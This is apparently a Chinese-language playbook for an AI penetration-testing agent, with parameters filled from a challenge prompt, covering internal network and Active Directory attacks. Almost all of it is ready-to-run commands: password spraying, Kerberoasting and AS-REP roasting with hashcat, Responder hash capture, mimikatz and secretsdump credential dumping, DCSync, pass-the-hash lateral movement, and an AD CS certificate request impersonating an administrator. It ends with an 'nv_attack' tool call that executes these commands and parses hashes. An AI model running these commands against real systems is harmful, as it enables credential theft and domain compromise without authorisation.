# 内网 / AD 渗透方法论（Network & Active Directory）

参数说明（调用方必须传入题干真实值，禁止原样保留或输出占位符）：TARGET、PORT、WORDLIST、THREADS、RATE、SPRAY_TEMPLATE、PIVOT_SLOT、RESULT_LOG。

## 1. 主机与端口枚举
- `nmap -sV -sC -p- TARGET -oA RESULT_LOG/nmap`；重点服务：445(SMB)、22、3389、5985(WinRM)、389/636(LDAP)、88(Kerberos)、53。
- 存活主机：`nmap -sn 10.0.0.0/24`、`fping`、`arp-scan`。

## 2. 口令喷洒（限速）
- `crackmapexec smb 10.0.0.0/24 -u users.txt -p 'Password1' --continue-on-success` 或 SPRAY_TEMPLATE 自定义脚本。
- 限速 RATE 防锁定（域策略阈值 5 次/30 分钟）；先探测 `net accounts` 锁定策略。

## 3. 域信息收集
- `ldapsearch -x -H ldap://DC -b "DC=domain,DC=com" "(objectClass=user)" sAMAccountName`。
- `adfind -h DC -u user -p pass -f "(objectCategory=user)"` 全量导出。
- BloodHound：`bloodhound-python -u user -p pass -d domain -c All` 采集域关系。

## 4. 漏洞利用
- 永恒之蓝类：MS17-010 / CVE-2020-1472（Zerologon，按指纹匹配版本直出验证链路）。
- Kerberos：AS-REP Roasting（`GetNPUsers.py`）、Kerberoasting（`GetUserSPNs.py`）、委派滥用。
- SMB：空会话枚举、SMBv1、pipe 探测。
- 中间人：Responder 抓 NTLMv2 hash → hashcat 爆破。

## 5. 横向与提权
- 哈希传递：`psexec.py -hashes LM:NT user@TARGET`。
- 令牌窃取：`secretsdump.py`、`mimikatz sekurlsa::logonpasswords`。
- 横向 PIVOT_SLOT：SSH 隧道 / socks 代理（chisel / frp）/ WinRM 隧道。

## 6. 全程记录
所有命令输出、凭据、路径写入 RESULT_LOG（JSONL），便于复现与清理。

## 输出
按 `ollie:` + `Title:` 票据格式输出，所有参数必须回填题干真实网段与目标值：端口枚举 → 口令喷洒 → 域信息收集 → 横向推进 → 落盘结果日志。


## 7. 域渗透扩展（v3.0 新增）

- AS-REP Roasting：`impacket-GetNPUsers DOMAIN/ -usersfile users.txt -format hashcat -outputfile asrep.txt -dc-ip DC`（无需密码，针对 `DONT_REQ_PREAUTH` 用户）。
- Kerberoasting：`impacket-GetUserSPNs DOMAIN/user:pass -request -outputfile kerb.txt -dc-ip DC`，`hashcat -m 13100 kerb.txt rockyou.txt` / `-m 18200` 为 AS-REP。
- DCSync：`impacket-secretsdump DOMAIN/user:pass@DC -just-dc-ntlm`（需 Replicating Directory Changes 权限）。
- SMB/WinRM 横向：`crackmapexec smb 10.0.0.0/24 -u user -H <nthash> -d DOMAIN`；`evil-winrm -i HOST -u user -H <nthash>`。
- AD CS：`certipy find -u user@DOMAIN -p pass -dc-ip DC -stdout`；ESC1/ESC8 模板配置检查；`certipy req -u user@DOMAIN -p pass -ca CA -template Template -upn admin@DOMAIN`。
- BloodHound：`bloodhound-python -u user -p pass -d DOMAIN -ns DC -c All` 或 `SharpHound.exe -c All --zipfilename bh.zip`；导入后查 shortest path to Domain Admins。
- `nv_attack tool=adplus args=["--dc","10.0.0.1","--domain","CORP","--user","u","--password","p","--mode","all","--dry-run","--json"]`：统一生成命令并解析输出（`--dry-run` 只出命令；无 `--dry-run` 执行并解析 hash/账户）。
